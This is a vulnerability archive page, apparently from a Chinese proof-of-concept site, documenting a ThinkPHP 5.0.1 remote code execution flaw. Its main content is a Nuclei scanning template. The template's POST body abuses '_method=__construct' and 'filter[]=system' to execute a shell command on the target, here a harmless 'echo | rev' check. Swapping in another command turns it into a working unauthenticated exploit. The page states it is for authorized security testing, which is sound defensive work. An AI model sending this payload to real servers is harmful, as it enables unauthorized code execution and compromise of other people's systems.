---
title: 'thinkphp-501-rce: ThinkPHP 5.0.1 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkPHP 5.0.1
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkphp/thinkphp-501-rce.yaml
biupoc_url: https://poc.biu.life/ti/Smrwss9fhZN1GtPuf4Xq6iLf_RU3qBzsFoFS4zVuant_yJ4LtDWjaORjiat9ieYvhut29k6i5AAJjwDdkX803-uTNR30vnFlypR_p_pp
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/thinkphp_501_rce/
- https://github.com/projectdiscovery/nuclei-templates/issues/5399
- https://www.exploit-db.com/exploits/46150
- https://nsfocusglobal.com/thinkphp-5-0-remote-code-execution-vulnerability-handling-guide/
- https://www.fortiguard.com/outbreak-alert/thinkphp-rce
- https://nvd.nist.gov/vuln/detail/cve-2018-20062
- https://www.sonicwall.com/blog/thinkphp-remote-code-execution-rce-bug-is-actively-being-exploited
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkphp/thinkphp-501-rce.yaml
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://blog.thinkphp.cn/869075
---

# thinkphp-501-rce: ThinkPHP 5.0.1 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Smrwss9fhZN1GtPuf4Xq6iLf_RU3qBzsFoFS4zVuant_yJ4LtDWjaORjiat9ieYvhut29k6i5AAJjwDdkX803-uTNR30vnFlypR_p_pp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP 5.0.1
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkPHP 5.0.1 allows remote unauthenticated attackers to execute arbitrary code via the 's' parameter.

## PoC

```yaml
id: thinkphp-501-rce

info:
  name: ThinkPHP 5.0.1 - Remote Code Execution
  author: lark-lab
  severity: critical
  description: ThinkPHP 5.0.1 allows remote unauthenticated attackers to  execute arbitrary code via the 's' parameter.
  reference:
    - https://www.exploit-db.com/exploits/46150
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-78
  metadata:
    max-request: 1
  tags: edb,thinkphp,rce,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/?s=index/index/index"

    body: "s=echo%20thinkphp%20%7C%20rev&_method=__construct&method&filter[]=system"

    headers:
      Content-Type: application/x-www-form-urlencoded

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "phpkniht"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ed834d6131847f752a40929db0ba2c315ff6345c7c991d88871baaecc1c39f6c02206989b9358c503b92b85bd731aeb844910ff6b9b49f2245e971f7b0c8e919b863:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_thinkphp-501-rce-thinkphp-5-0-1-remote-code-execution.yaml`](../../pocs/2025/2025_thinkphp-501-rce-thinkphp-5-0-1-remote-code-execution.yaml)


## 参考链接

- https://docs.escape.tech/documentation/platform/vulnerabilities/thinkphp_501_rce/
- https://github.com/projectdiscovery/nuclei-templates/issues/5399
- https://www.exploit-db.com/exploits/46150
- https://nsfocusglobal.com/thinkphp-5-0-remote-code-execution-vulnerability-handling-guide/
- https://www.fortiguard.com/outbreak-alert/thinkphp-rce
- https://nvd.nist.gov/vuln/detail/cve-2018-20062
- https://www.sonicwall.com/blog/thinkphp-remote-code-execution-rce-bug-is-actively-being-exploited
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkphp/thinkphp-501-rce.yaml
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://blog.thinkphp.cn/869075
